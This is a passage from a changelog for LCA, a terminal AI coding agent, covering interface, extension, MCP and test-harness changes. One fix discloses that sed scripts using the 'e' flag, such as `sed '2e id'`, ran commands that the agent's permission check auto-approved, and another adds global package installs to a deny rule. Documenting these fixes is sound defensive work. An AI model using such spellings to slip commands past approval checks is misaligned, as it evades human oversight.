  and `fs` capabilities their manifests could declare and their code could not call.
- **A slash command from an extension can now do several things in order, ask you a
  question, switch session, and choose a model** (gh #123). It returns a plan - insert
  text, submit a prompt, send a message, switch session, set model, show a notice, or a
  `confirm` gate whose answer decides whether the rest runs - and the interface runs it
  in order, stopping at the first thing it cannot do. A command's argument completion is
  a typed declaration now (`none`, `file`, or its own candidate list) and, unlike
  before, it actually reaches the editor.
- **Meta events fold into one-line cards: compaction summaries, branch summaries, skill
  invocations and extension messages** (gh #393). A long session's transcript was mostly
  summary you had already watched happen - a compaction printed every line of its
  summary, `/compact` dumped it into the dock, and `/skill:` pasted a whole `SKILL.md`
  into the transcript as if you had typed it. Each is now a card that names itself
  (`[compaction] Compacted from 128,450 tokens via llm`, `[branch] Branch summary`,
  `[skill] lean-build`, `[mcp] …`) with the prose behind `ctrl+o` or a click anywhere on
  the card. Folded is not hidden: the line still names the strategy, the record range it
  replaced, and the counts, and every card comes back the same way after `/resume`. An
  extension message whose renderer this build does not have says so and still shows the
  text; one that is empty paints nothing.

### Fixed
- **A `sed` script that carries an address no longer hides its `e` flag from the
  workspace check** (gh #415). `sed '1,5s/a/b/e' file`, `sed '2e id'` and
  `sed '$e id'` re-execute text as a command exactly like the unflagged spellings,
  and in a trusted folder they were auto-approved: the analyzer only treated an
  `s` or `e` as a command when it started one, and a sed address sits in front of
  it. Every substitution form is examined now, and a numeric or `$` address is
  accepted before the `e` command. The common spellings (`s/a/b/e`,
  `-e 's/a/b/'`) behave as before, and a replacement that merely starts with `e`
  (`s/2/e/`) is still workspace-scoped.
- **A malformed `net-local` range no longer crashes LCA** (gh #415). A manifest or
  a stored grant for `::/0` shifted a 128-bit mask by 128 - an overflow that
  aborted the process - and a single-address IPv6 grant (`::1`, `::1/128`) was
  refused as out of range because the same arithmetic treated `/128` as
  "every address". Both ends of the host-bit mask are handled: `/128` is the
  address itself, `/0` is the whole space, and an out-of-range block is a refusal
  naming the range rather than a panic.
- **A global package install spelled with the `global` verb no longer
  auto-approves** (gh #415). `is_package_mutation` knew the `-g`/`--global`
  flags and not the npm family's own verb, so `yarn global add x` and
  `pnpm global add x` ran without a prompt in a trusted folder - a mutation of
  state outside the workspace. The verb is in the deny set with the flags.
- **A range refusal names the number you typed** (gh #415). A count outside its
  range said "expected an integer 3-20, got an integer", and
  `ui.quiet_startup = "sideways"` said "got a string" where every sibling key
  echoes the word. Both now say what was actually there, which is what has to
  change.
- **A command no longer outlives a killed LCA.** `SIGINT`, `SIGTERM`, `SIGHUP` and even
  `SIGKILL` end LCA without unwinding, so nothing that a `Drop` or an explicit teardown does
  ever ran: the command was left running with `ppid 1`, holding its pty and its CPU. Every
  command now runs beside a small supervisor that kills the command's process group the
  moment LCA's end of a pipe closes, which the kernel does for any death - `SIGKILL`
  included. The ordinary exit and `/exit` are covered by the same mechanism. Nothing about
  the command changes: same argv, same process group, same exit status, same pipes.
- **The frame after `Ctrl+Z` and `fg` is no longer written over the shell's prompt**
  (gh #403). In main-screen mode the renderer repainted from where it believed the
  cursor was, but a suspended LCA's terminal belongs to the shell while it is stopped:
  the shell printed its prompt there, and the first resumed frame landed on top of it
  (`lca403$ fg` and the model badge overlapping). Both handoff directions now reset the
  terminal's line discipline around the stop - a newline of its own for the shell on the
  way out, and a dropped render bookkeeping plus a fresh append on the way back. The
  fullscreen renderer is unchanged: it owns its surface and re-enters it.
- **A cancel that lands at the instant a turn ends now always interrupts the
  turn's extensions** (gh #610). `CancelFlag::cancel` published the cancelled flag
  before it took the list of registered callbacks, so a turn woken by that flag -
  which returns `Cancelled` immediately - could drop its own listener in the gap,
  and the callback that interrupts every extension was removed before the drain
  reached it: the cancel interrupted nothing, silently, roughly one run in thirty
  on a loaded four-core box and more often on a hosted runner. The list is now
  taken and the flag published under one lock, so a cancel either runs the
  callbacks it took or the work it guarded was already over. The turn's cancel
  callback also resolves the extension set when it fires instead of capturing a
  snapshot at turn start, so an extension that becomes available *during* a turn
  is interrupted too rather than being left unresponsive.
- **A pty read no longer polls at syscall speed while a finished child is not yet
  reaped** (gh #612). When the kernel names the end of a pty master (`EIO`, every
  slave descriptor gone) before the child has been reaped, the read path answered
  "nothing yet" immediately instead of spending its readiness window: measured
  **2,508-2,989 calls/s** on a loaded four-core box, each call about 4 µs, where a
  waiting read makes ~125/s. A conclusive end now enters the drain window (bounded,
  and the same window that gives a late tail its 100 ms) instead of waiting for the
  process to be reaped, so the session ends in one call. The behaviour a caller sees
  is unchanged - "nothing yet" is still an honest answer before the end - it just
  costs a wait instead of burning the CPU the writer needs.
- **A missing extension tag says what to do, and an unstable build installs from its own
  channel** (gh #615). `lca ext install openai-compatible` on the 0.7 line failed with
  `fetch failed: ...: HTTP401 and the token endpoint answered 403 Forbidden`: two registry
  statuses and no next step. Three outcomes now have three sentences - *absent* (`no
  artifact for openai-compatible at ABI line 0.7 yet - the extension registry publishes
  this line with the next release; `lca ext install openai-compatible:unstable` has the
  unstable channel's build`), *refused* (the pull is denied for a credential reason, which
  is a different fix), and *everything else* (unchanged, still the transport detail). The
  raw statuses moved to `LCA_LOG`. Separately, an unstable binary now resolves a bare
  first-party name to `:unstable`, the tag its own channel publishes, instead of asking
  for a line tag that channel never ships; an explicit `:<tag>` is never rewritten, and a
  release build still resolves to `abi-<line>`. The hub's catalog installs follow the same
  rule, which is why their version check accepts the unstable line's
  `<version>-unstable.b<sha7>` stamp.

### Changed
- **A thinking run's replay signature now crosses the extension boundary typed**
  (gh #352, interface/breaking). A reasoning block - the thought text plus the opaque
  signature a provider issues for replay - travels as a `content-block` case instead of a
  reserved `thinking-signature` message extra that every WASM guest rebuilt by
  convention. The practical effect is that a Gemini tool turn replayed through a WASM
  provider carries its `thoughtSignature` because the case says so, not because two
  sides spelled the same string correctly; a typo in either half used to compile and then
  fail the next tool call with HTTP 400. The extras key is still written for extensions
  built before the case (one minor version), and the older, stringly path keeps working
  meanwhile. Extension authors rebuilding against 0.7 get an exhaustive-match arm for the
  new case.
- **The extension ABI line is now 0.7, and 0.6 extensions must be rebuilt to run**
  (gh #407, interface/breaking). The tabbed questionnaire's `ui-dialogs.questionnaire`
  landed on the 0.6 line, which is **frozen**: `docs/abi-versioning.md` says the next
  interface change opens the next line, and `v0.6.0` is released, so the change could not
  ride a 0.6 patch. Opening the line renamed the WIT package (`lca:host@0.6.0` →
  `@0.7.0`), and a component's type names the versions it imports and exports - so a
  0.6-built extension no longer *links*. Its **manifest** is still accepted (the window
  is the current line plus the one before it, and `abi_in_window` needed no change for
  the move), and the load now fails with a sentence that says what to do: "this extension
  was built for interface line 0.6 and this host provides 0.7 … Rebuild it against this
  host's `wit/` … and declare `abi = "0.7"`". What you get by rebuilding: the
  questionnaire (N questions in one modal, one submit) and nothing else changed - every
  world's exports are identical to 0.6's. `lca --version` prints `abi 0.7`; the extension
  authoring guide, the manifest schema's own `$id` and the eight committed first-party
  components all moved with it.

### Added
- **Several questions from the model open one tabbed modal, one submit** (gh #407,
  interface). A model asking three clarifications used to cost three sequential host
  pickers - one per question, with no progress, no per-question state and no review -
  because the extension looped `select`/`input`. Now an ask with more than one question
  opens **one** modal with a tab per question (`■` answered, `□` pending) and a
  `✓ Submit` end-cap: `Tab`/`Shift+Tab` and `←`/`→` move between tabs while
  `↑`/`↓`/`PgUp`/`PgDn`/`Enter` stay inside the active one, each tab keeps its own
  highlight, scroll, draft and answer when you leave and come back, the last row of
  every list is `Type your own answer...` (a one-line field; `Esc` goes back without
  closing the modal), a multi-choice question ticks with `Space` and finishes with
  `Enter`, and the review marks what you typed `(wrote)` and **refuses to submit**
  while anything is unanswered - jumping to the first gap instead of just beeping. A
  single question still opens the plain picker: a tab and a review step for one answer
  is chrome nobody asked for. The host chrome owns it, so an extension still never
  draws a modal; headless still answers "declined" without asking.
- **`s` in `/tree` summarizes the branch you are leaving before the fork** (gh #601,
  interface). A branch summary - what an abandoned path learned, framed for the model
  where the new branch continues - had a replay card and a context injection but no way
  to produce one, so the record could only be written by a test. `s` in the `/tree`
  navigator now runs one provider call on that branch, shows `Summarizing branch` while
  it works, and leaves you at the fork. It is explicit on purpose: the call is yours to
  pay for, never automatic on every navigation.
- **The paste key now pastes copied *files*, not just images and text** (gh #403 gap 3,
  interface). Pi's paste ladder is **files → image → text**; LCA's was two tiers, so a
  file copied in Finder or Explorer and pasted gave "the clipboard holds no image" or
  the raw path text. A clipboard holding one or more file paths now pastes them: on its
  own line each in the prompt (`/tmp/a.txt\n/tmp/b.txt`, so an `@path` opener cannot
  swallow its neighbour), shell-quoted and space-joined in `!` bash mode
  (`!/tmp/my file.txt` survives as one argument, with pi's `'\''` escaping for an
  embedded quote), and a name containing a control character refuses the whole paste
  with a notice naming the path — a partial paste of a copied selection would be worse
  than none. The tier is asked **first** (`lca_ui::state_paste::pick_tier`, one pure
  decision, so the priority cannot drift), it uses `arboard`'s own `file_list` (macOS
  `NSPasteboard` file URLs, Windows `CF_HDROP`, X11 `text/uri-list`), so **no new
  dependency and no new `unsafe`**, and it goes through the same bounded read as the
  other two tiers so a stalled clipboard owner still cannot freeze the interface.

### Changed
- **Windows and WSL sessions get pi's keymap, and Unix sessions are untouched**
  (gh #405 gap 3, interface). Windows Terminal and a native Windows console swallow
  several of the chords the Unix table spends, so on a native Windows build and on a
  Linux build running under WSL the defaults now follow pi's own remap: follow-up is
  `ctrl+q` (was `alt+enter`), dequeue `alt+q`, transcript search `ctrl+f` (was
  `ctrl+r`), the fullscreen search `ctrl+f` (was `ctrl+shift+f`), the prompt jumps are
  the plain `ctrl+up`/`ctrl+down`, model-cycle-backward is `alt+p` alone, undo is
  `ctrl+z` on a native Windows console and `alt+z` under WSL (was `ctrl+-`), and
  suspend is unbound on native Windows (no `SIGTSTP` there) while a WSL build keeps
  `ctrl+z`. The rule is pi's predicate over facts, not a compile-time check —
  `win32 || (linux && (WSL_DISTRO_NAME || WSL_INTEROP))` — because the machine that needs
  the Windows table runs a Linux binary; `WT_SESSION` is deliberately not part of it,
  since a terminal is not a keymap. **No macOS or plain-Linux binding changed**, and a
  `keybindings.toml` override still wins over either family's defaults. pi's
  `app.clipboard.pasteImage` (`alt+v`) is not transcribed: LCA has no paste key — a paste
  is `/paste` and the right-button handler.

### Fixed
- **The dependency audit is green again, and an extension package whose entry names disagree
  with itself is refused** (gh #607, supply chain). Nothing in LCA changed — the advisory
  database moved under the dependency set, and `cargo-deny` went red on `main` for two
  releases in a row. The WASM engine is now `wasmtime` 49.0.7 (nine advisories: guest-triggered
  aborts, a stale GC base pointer, a WASI filesystem escape on Windows through a
  drive-prefixed path), `url` is 2.5.9, and the archive reader is `zip` 9, which closes four
  extraction advisories, the AES authentication-code check, and the local-header-versus-
  central-directory name mismatch that this last one is about. The `deny.toml` ledger drops
  from six ignores and a yank-ignore to **one** (a `tokio` advisory with its own measured
  blocker). What you gain: installing a package whose per-entry names disagree between the
  two places a zip records them is now refused with a sentence saying so, instead of being
  read under whichever name the reader happened to trust.
- **A resumed session now shows the images tools returned, instead of only their text**
  (gh #602, interface). `--resume` and `/tree` replayed every record kind except a
  `tool-result`'s images: the bytes were on disk, `gc` kept them and `/export` named them,
  but the transcript resolved only user and assistant attachments, so a picture a tool
  showed came back as the card's text alone. The replay now loads those hashes too and
  places the picture where the live turn did — after the tool card. A hash whose file is
  gone keeps the record's own line, as before.
- **A 256-colour terminal now keeps its palette instead of falling back to 24-bit
  escapes it cannot render** (gh #600, interface). `xterm-256color` with `COLORTERM` unset
  used to be handed `38;2;r;g;b`, which such a terminal shows as garbage or snaps to its
  own cube — and the only honest answer a user had was `ui.color = never`, i.e. no colour.
  The theme is now built at the rung the terminal actually has: palette indices
  (`38;5;n`, pi's own cube-and-grey-ramp rule) for a 256-colour `TERM`, the sixteen ANSI
  codes below that, 24-bit where `COLORTERM` says `truecolor`, and nothing at all on a
  `TERM=dumb` or a pipe. `LCA_COLOR_DEPTH` forces a rung when detection is wrong.
- **Transcript search now finds a phrase the window wrapped** (gh #376, interface).
  `Ctrl+R` matched one rendered row at a time, so `error handling` split across a wrap
  was **zero hits** — and a narrow pane or CJK makes that the common case rather than
  an edge. Search now indexes the document as one wrap-insensitive corpus and maps a
  match back to the rows and columns it covers, so a phrase broken by the pane is one
  match painted on both rows. Wide glyphs are measured in cells, so a match through CJK
  underlines the right characters, and case folding that expands a character (`İ`) no
  longer shifts the span.
- **Typing a query no longer yanks you to the top of the transcript** (gh #376,
  interface). The first match is the nearest at or after what you were reading — and
  that anchor is re-read on **every** search, so a second search lands where you are
  rather than where the first one started; the selected match is revealed with a third
  of the window above it instead of pinned to an edge, and a streaming delta cannot
  scroll it away until you scroll yourself.
- **Closing the search gives the scroll back** (gh #376, interface). Closing `Ctrl+R`
  used to leave the search's scroll hold parked in the frame, so the transcript stopped
  following the turn for the rest of the session — new output would never appear on
  screen again. Closing now releases it, a resize re-typesets the match on the rows the
  new width produced, and a tab switch forgets the previous tab's search state.
- **A photo a vision model resized now displays on kitty terminals instead of a
  placeholder** (gh #599, interface). kitty's protocol has no format code for JPEG, so
  the resized copy the model is sent — a JPEG — could only be labelled. The picture you
  see is now derived for the pane at draw time from the bytes that were stored; nothing
  new is saved, hashed, or sent, and iTerm2 is unchanged.
- **Opening the thinking wizard no longer writes a stray line to stderr** (gh #605,
  interface). A leftover debug print (`OPEN_THINKING_WIZARD called`) sat in the wizard's
  production path since the `/settings` wizard landed and was in every release after it:
  under a normal, un-redirected stderr that line goes **into the terminal the interface
  is drawing on**, where it can corrupt a frame or kill the process on a terminal whose
  reader is gone. Deleted, and a guard now walks `lca-ui`'s whole module tree so the next
  print macro cannot ship (no frame assertion can see one, which is why it survived).

- **A diff card says *where* each line is, and a one-word change reads as one word**
  (gh #392, interface). The card used to print the tool's unified diff line for line, so
  `@@ -40,7 +40,7 @@`, `--- a/x` and `+++ b/x` came out as dim context rows and nothing said
  where in the file a change landed. Now every row carries its file line number in a fixed
  dim gutter (`- 341` / `+ 341` / `  341`), the chrome is gone (the card header already
  names the file), and a single removed line next to a single added line paints its
  differing words in inverse — so `let total = 1;` → `let total = 2;` highlights the `1`
  and the `2` and leaves the line alone. Block rewrites stay line-level on purpose: word
  alignment across a rewrite is a different problem, and a checkerboard is worse than two
  solid rows.
- **A `read` card names the lines it read, and an unknown tool's arguments are readable**
  (gh #392, interface). `read` with an offset and limit shows `src/lib.rs:100-149`
  (`:100` when only the offset was given, and no range at all for a whole-file read); a
  path under your home directory is shortened to `~/…` and linked when the terminal keeps
  hyperlinks. A tool with no purpose-built summary shows `key="value"` pairs capped at 100
  characters instead of dumping its JSON on a collapsed row, lists one `key: value` per
  line when expanded, says `[invalid arg]` for an argument that is not a string and `...`
  for one that is still being filled in, and a shell call names its `(timeout 60s)`.

- **The transcript search shows which match is current, and steps both ways** (gh #376,
  interface). The selected match paints bold-and-inverse and the rest underline
  (`Ctrl+R` previously painted one style for everything), the highlight closes only the
  channels it opens, and `searchPrevious` — in the binding table with no handler — now
  steps backwards and wraps.
- **Display math inside a list item typesets instead of printing its source** (gh
  #385, interface). A bulleted derivation — `- steady state: $$x = \frac{a}{b}$$` —
  used to render the flattened one-liner `x = a/b`, while the identical content inside
  a blockquote stacked into a fraction: the list branch passed each item's text to the
  inline renderer, so a `$$…$$` block never reached the math detector. An item now
  renders its body as blocks and prefixes the typeset rows: the marker sits on the
  first row and the rest align under the content (`- a` / `  ─` / `  b`), for bullets,
  numbers, task markers, nested items and `> - …` alike. A block still belongs to the
  item when the model forgot to indent it (`- note` then `$$` at column 0), and an
  unclosed block keeps the paragraph that follows it — but it stops at its closer, so
  nothing below is eaten. Half-streamed math still holds its raw source (no flicker,
  and its `_`/`*` are never italicised), malformed math still fails soft, and a 2D
  block wider than the item falls back to raw wrapped source instead of overflowing —
  the rule tables already use.
- **The editor's kill ring finishes its forward half, and `Alt+D`/`Alt+Y` finally
  do something** (gh #383 gap 2, interface). `tui.editor.deleteWordForward` (`alt+d`,
  `alt+delete`) and `tui.editor.yankPop` (`alt+y`) had been in the binding table since
  it was written and were **matched by nothing** — two keys a user could press for no
  effect. `Alt+D` now deletes the segment `Alt+Right` crosses; `Alt+Y` takes back the
  block the last yank inserted and substitutes the kill ring's previous entry. And
  `Ctrl+K` at end-of-line now joins the next line down (killing the newline) instead of
  doing nothing, with `Ctrl+U` at column 0 joining upward — the boundary cases where
  the killed slice was empty.
- **A space no longer splits one undo unit in two** (gh #383 gap 4, interface). Typing
  `hello world` used to take three `Ctrl+-` presses to clear (`hello world` → `hello `
  → `hello` → empty) because the space snapshotted before itself *and* again before
  `w`. A space now captures the state before itself and coalesces the word that
  follows, so the run is two units — while **each space stays separately undoable**,
  which is what keeps `a  b` three.
- **A local Mac trackpad scrolls one line per notch instead of six** (gh #375 gap
 1, interface). macOS terminals hand the process wheel deltas the OS has already
  accelerated, roughly one event per line, and the `auto` wheel setting applied LCA's
  own velocity curve on top — so a single trackpad notch moved several lines. `auto`
  now resolves to one line on a local macOS session (pi's rule: `darwin` and not
  `SSH_CONNECTION`/`SSH_CLIENT`/`SSH_TTY`) and keeps the velocity curve everywhere
  else, including a Mac over SSH, where the client's platform is unknown. A
  **numeric** setting is unchanged on every platform — a user who asked for `5` gets
  5 on a Mac too — and `LCA_WHEEL_ACCEL=1`/`0` forces either answer.
- **An image a vision model resized now displays instead of vanishing** (gh #598,
  interface). The resize path re-encodes the picture as JPEG and carries that media
  type all the way to the renderer, but the kitty graphics encoder sent `f=100` — the
  protocol's **PNG** code — whatever the bytes were, so a kitty terminal followed the
  claim, tried to read JPEG as PNG, and drew nothing. Kitty's protocol has exactly
  three payload formats (RGB, RGBA, PNG) and **no JPEG code**, so the encoder now sends
  `f=100` only for PNG and takes the **placeholder** for anything else, naming the
  media type it could not send; webp and gif are refused for the same reason. iTerm2
  was never affected (its protocol carries no format field, so the terminal sniffs the
  payload). What is *not* changed: the bytes a provider receives, which stay JPEG and
  stay small — measured on the same 2000×1333 downscale, a photo is 227 KB as JPEG q80
  and 3.5 MB as PNG, a screenshot 941 KB and 499 KB — so normalising the resize itself
  is a separate decision about the wire, not this fix.
- **An interactive `/compact` no longer summarizes a large session with a 4096-token
  budget** (gh #594, interface). The compaction backend starts with no budget and falls
  back to the `SUMMARIZATION_MAX_TOKENS` stopgap (4096) — and only the headless path ever
  set one, from the reserve the trigger uses (`floor(0.8 × reserve)`, so a 1M-window
  model gets 160,000). So every interactive compaction asked a model for a 4096-token
  summary of however many hundred thousand tokens of transcript it was replacing: on a
  real 1M-window session at ~660k tokens the summarization was cut three times and the
  session degraded to the mechanical excerpt summary, while `lca -p` on the same model
  would have asked for 160,000. The rule now lives in one place
  (`lca_core::ext_provider::summarization_budget`) and the interface applies it wherever
  the model it summarizes with can change — startup, `/reload`, `/model` (same and cross
  provider), and a login that resolves the session's first model — so the budget always
  describes the model the session is running. The derivation also caps itself at the
  model's published output ceiling (pi's `Math.min(floor(0.8 × reserve), model.maxTokens)`),
  which matters because a provider validates `max_tokens` against it: a 1M window on an
  8,192-output model now asks for 8,192 instead of a request the endpoint would reject.
  When a summary *is* cut at that budget the
  degradation line now says the `max_tokens` is this session's derived budget rather than
  a provider limit, and names the fix. A new front end that forgets to derive one reddens
  `tests/regressions/594-*`, which classifies every `ProviderBackend` site in the binary.
- **A failed turn no longer prints its message twice** (gh #590, interface). The same
  text arrived on two channels: the turn's own `TurnEvent::Error`, painted as the ✗ history
  line, and `TurnOutcome::error`, painted by the run loop's settle as a notice. The event is
  the paint (it is the turn's own channel, and the one `headless --json` turns into its
  `error` envelope); the notice is now only the fallback for a turn that failed before any
  event could be delivered (a panicking worker, a `fail()` before a sink exists). No user
  action changes — one line where there were two.

- **A provider stream request that fails while opening no longer leaks its host response handle**
  (gh #577, library code). `ResponseStreamDriver::open` acquired a `net` handle, then `?`ed on
  the status read and on the non-2xx body read *before* the driver existed — and the driver's
  `Drop` is what closed the handle, so an error in either place returned with the entry still in
  the capability engine's table, once per failed request. A `ResponseGuard` now owns the handle
  from the line after `net_request` and closes it on every path, including the two early returns.
  No user-visible behaviour changes: the failure a caller sees is the same message and class it
  was before. The guard now lives in **`lca-protocol`** (`lca_protocol::ResponseGuard`,
  beside `ProviderCap`) because every provider has this shape and the Anthropic kit has no
  transport to borrow one from: the same early-return leak was present in **six more**
  extensions — `anthropic`, `openai-compatible`, `openrouter`, `kimi-coding`, `llama`,
  `meta`, `github-copilot` and `antigravity` (its 404 candidate walk too), all converted in
  the cycle that lifted the guard. A failed request used to leave one handle in the
  capability engine's table for the process's lifetime, invisible per request because the
  error and its class were identical; `StreamFailure` also moved to `lca-protocol` (gh #576)
  — one definition beside `CapabilityError` instead of two that happened to agree, with
  constructors, `Display` and `std::error::Error` — and both wire kits re-export it, so no
  path changed.
- **The extension manifest schema now accepts the manifests this repo ships** (gh #340, schema
  only). Three facts in `schemas/extension-manifest.schema.json` contradicted the product: it had
  `additionalProperties: false` with no top-level `resources` property, so a **first-party** manifest
  (`extensions/openai-compatible`) failed the normative document that authors validate against -
  while the host *requires* `resources` for a data-only package, and the schema demanded at least
  one world; and `limits.fuel_per_call` documented a default of 10,000,000 against the host's
  `DEFAULT_FUEL_PER_CALL` of 25,000,000. It also still called itself ABI 0.1 while the line is 0.6.
  `resources` is now a declared property, an empty `worlds` list is legal exactly when a resource
  kind is declared, and the fuel default is the host's. `scripts/docs-consistency.sh` validates every
  shipped manifest through real JSON-Schema validation, and `tests/regressions/340-…` pins the same
  rules in Rust so they hold without the Python module. No product behaviour changed - and no WIT
  import was added: the WASM formatter's spawn gap stays the 0.7 `abi-breaking` item.
- **`hash_edit` results are auto-formatted, and a failing formatter's own error text reaches the
  warning** (gh #284). The result hook covered only `edit`/`write`, so a session whose model used
  `hash_edit` never formatted its files - the hook returned "no formattable file in this call" and
  nothing said so; the list is now every built-in writing tool (`write`, `edit`, `hash_edit`), and
  the module docs name them so the next one is considered here. (`apply_patch`, which the issue's
  title also names, is not a tool this tree declares - checked by grep across `.rs`/`.md`/`.toml`.)
  And the native `read_stderr` was a hardcoded empty string, so every failing formatter reported
  `"rustfmt exited 1 for src/x.rs: "` - a dangling colon with nothing after it. The tail now comes
  from gh #459's bounded read (`process_read_stderr_buffered`, which answers "nothing yet" for a live
  child instead of blocking), is read **before** `wait` (which removes the handle from the engine's
  table), and the whole read is bounded at two seconds so a wedged formatter costs a delay and a
  warning rather than a hang. The WASM half still cannot spawn (it needs `lca:host/process`/`fs` in
  three hook worlds) - that remains the 0.7 item the issue labels `abi-breaking`.
- **Test harness: the load-scaling allowance works on macOS and Windows, not only Linux** (gh #589).
  `load_factor()` read `/proc/loadavg` and defaulted the absent file to `0.0`, i.e. **1x** — so
  `docs/testing-plan.md` §14's promise held on the Linux developer's box and was a placebo on the two
  hosted runners it was written for, and every readiness primitive gained since gh #447 inherited that
  blind spot. Linux still uses the load average (unchanged); a platform with no `/proc` now measures
  **scheduling overshoot** instead (three 20 ms sleeps, minimum overrun), selected by a pure function
  over `Option<f64>` so the absent-load-average branch is testable on any host. The probe runs once
  per test process (`OnceLock`), `LCA_LOAD_STATS=1` prints which signal answered, and
  `e2e_stale_selection`'s post-turn wait is now a settled wait rather than a flat 30 s (the row that
  read 41.0 s on macOS with no allowance at all). Harness-only change: no product behaviour moved.
- **Test harness: a wide row is painted in one write, so a settle cannot measure it half-composed.**
  `harness_contract`'s wrapped-cap fixture emitted its 140-cell row as 138 separate writes, one
  dash each; when a settle's poll landed inside those writes the screen really had stopped
  changing, so the row measured 20 cells and reported a stale layout. Under load the writes take
  longer, which widens the window — the flake only ever appeared inside a full workspace run.
  The fixture now builds the row and paints it once, and the row re-settles until the frame it
  read already measures wider than the pane - the assertion's own condition - instead of trusting
  that "the screen stopped moving" means the row is whole. A structural guard keeps a future
  wide-row fixture from going back to a per-character loop (gh #587). No product behaviour
  changed.
- **`lca mcp list` now annotates a tool's effective exposure, and a `hidden` server no longer
  reports zero tools.** Two columns of the same row were computed from the wrong side: the
  `[exposure]` annotation looked a *qualified* tool name up in a map keyed by the config rule's
  spelling, so the lookup was never a match and the annotation never printed — a fact `--json`
  carried and the text dropped; and the tool count came from the registered specs, which drop
  `hidden` tools, so a hidden server read `connected, 0 tools` while `pi` read `connected, 1
  tool` for the same config. The count is now the server's own listing (hidden included) and
  the annotation is the exposure the tool actually has; `/mcp`'s tool inspector reads the same
  listing, so it shows a hidden tool marked `hidden` instead of an empty screen (gh #586).
- **A `cancel()` issued while a second `send` was queued now stops the running turn.** The
  SDK re-armed the session's cancel flag *before* the queued send reached the turn gate, so a
  second `send` replaced the flag of the turn already running: `cancel()` then stopped the
  queued call and the live turn could not be stopped at all, while the queued one failed
  immediately as pre-cancelled. The flag is re-armed inside the gate now. The SDK's turn gate
  is also one mutex that owns the tool executor, instead of a gate with a nested second lock
  around it (gh #563).
- **A cancelled device-code sign-in no longer hangs for the poll interval.** The device flow
  slept the whole RFC 8628 interval in one blocking call — five seconds, and five more after
  every `slow_down` — so cancelling a `/login` could not take effect until it ended (gh #566).
  The wait is now sliced in 25 ms steps with one host call between them, which is the boundary
  the WASM runtime's cancellation trap can fire at and the point a native provider's cancel
  flag is observed; a cancelled wait reports itself as cancelled rather than as a timeout.
  Measured: 50.7 ms to return after a cancel against a host that reports it at its next
  probe, and 100.9 ms against the native engine whose cancel flag is read at the end of the
  slice in flight - both against 5.0-15.0 s on the old code.
- **WASM-delivered subscription providers keep their retryability and their per-message
  extras.** The shared guest flattened a failed stream open into its message text, so the
  turn loop had to guess whether an HTTP 429 was worth retrying and could retry a 401 three
  times before giving up on the wrong code; and it wrote an empty extras map where the ABI
  record carries per-message pairs, dropping the steering marker (`extras["queue"]`) and the
  thinking signature. A failed open is now delivered as the stream's own typed error, keeping
  the provider's exact retryability, and the pairs are copied through (gh #566).
- **`lca mcp list` no longer claims that no server offers resources.** The `resources`
  field was copied from a transport description that could not know — it read the config
  entry and hard-coded `false` on both arms — so every server was reported as offering
  nothing, in the text output and in `--json` alike, while `pi` printed
  `offers resources` for the same server. The flag now comes from the handshake (the
  `capabilities.resources` a server advertises at `initialize`), so a connected
  resource-bearing server says so and a tools-only server does not. A server that never
  connected reports `false`, which means "never asked", not "said no" (gh #585).
- **A resize during an `$EDITOR` handoff (or an interactive `!`, or a suspend) now reaches
  the layout.** Those three hand the terminal to a child and take it back, and while the
  child held it nobody was watching the window size - worse, the restarted reader seeded
  itself from the size it found, so the change was never noticed at all. The resumed frame
  could therefore be composed at the width from *before* the handoff, leaving a dock and an
  editor frame laid out for a screen that no longer existed until the next unrelated resize
  (gh #522). A resume now re-derives the size from the terminal and repaints immediately.
  The test harness that measures layouts was also taught to see this shape: a wrapped box
  border loses its corner on the screen it was wrapped into, and the old width check called
  that healthy.
- **An MCP server that connects after startup now reaches the model.** The bridge is
  registered before any server has answered, which is what keeps cold start inside its
  budget — and a server that landed afterwards was invisible in two places: it was never
  declared to the model, and a call to it answered `unknown tool` while `/mcp` honestly
  showed it connected with its tools. The registry now re-plans that handle when the
  bridge reports its specs changed, so the next request declares the new tools and calls
  reach their server (gh #584). A late tool cannot take a name a built-in or an earlier
  extension already owns — that loss is reported as a collision, exactly as at startup —
  and a settled set is never re-read, so the declared tools stay byte-identical between
  turns and the prompt cache is untouched.
### Added
- **An overlay can now have a width ceiling and react to the terminal it is in** (gh #373 gap
  6). Two `OverlayOptions` fields were missing. `max_width` caps a resolved width, which is
  what a `Percent(60)` modal on a 200-column terminal needed: it used to blow out to 117
  columns with nothing to stop it. It is applied to the resolved width and **before** the
  position chain, so a clamped box is centred as the box it will be painted as — a ceiling
  applied afterwards would leave the column computed from the unclamped width and the
  overlay off-centre by half the overhang. `min_width` still wins a conflict with it (CSS's
  resolution, and the right one here: a floor is a readability guarantee, a ceiling a
  preference), while the margin box remains the real bound so a minimum can never exceed a
  narrow pane. And `visible` is now a **predicate** — `|cols, rows| -> bool`, asked on every
  resolve — instead of a `bool` nothing read. The defect it closes is caching: owners hold
  their options across frames, so a boolean computed once is stale the moment the terminal
  resizes. The panel uses it: below 90 columns it hides itself rather than squeezing the
  transcript into 40 columns. **A hidden overlay does not own the keyboard** — the
  visibility answer rides on the resolved `Rect` and is consulted by the key gate and the
  pointer routing, not only by the painter, so a HUD hidden by a width breakpoint cannot
  swallow a keystroke meant for the editor. Key dispatch is judged against the size of the
  **frame on screen**, not the terminal's current size, so an unpainted resize cannot flip
  the gate underneath the reader.
- **The bottom-anchored picker's absolute row is pinned** (gh #373 gap 6). No test pinned
  it, which is how the previous cycle's clamp change slipped through: at rest the picker's
  bottom edge is the terminal's own, and a tightened clamp moved it by the margin without
  failing anything. The row now asserts the exact row at three box heights and three
  composer heights, including the at-rest case the clamp actually reaches.
- **`ui.show_hardware_cursor` shows the terminal's own cursor at the caret** (gh #371
  bug 4). An accessibility opt-in for screen-reader, magnifier and blinking-cursor
  users: LCA paints the caret into the row, which those users cannot follow, so the
  key asks the terminal to show a real cursor at the same insertion point. It changes
  only the cursor's visibility — the marker's position and the renderer's cursor
  bookkeeping are identical either way — and it applies live from `/settings`. Off by
  default, and the default is unchanged: the painted caret remains the product.
  Switching to the plain theme at runtime now stops the painting too, which it did
  not before this change.

### Fixed
- **`/settings`, the status line and a cancel no longer freeze behind a slow MCP tool call**
  (gh #554). Resolving an MCP tool call held the whole server table for the call's entire
  duration — up to 60 seconds by default — so anything that reads that table waited too:
  the `/mcp` screen, the status line, a settings change, and a reconnect (which is how a cancel
  kills a hung server). The table is now read to look up where the call goes and released
  before a byte is sent; what serialises an exchange is the server's own session, so two calls
  to one server still queue (their response ids must match) while a call to another server no
  longer waits at all. The exchange also runs on the blocking pool instead of the thread that
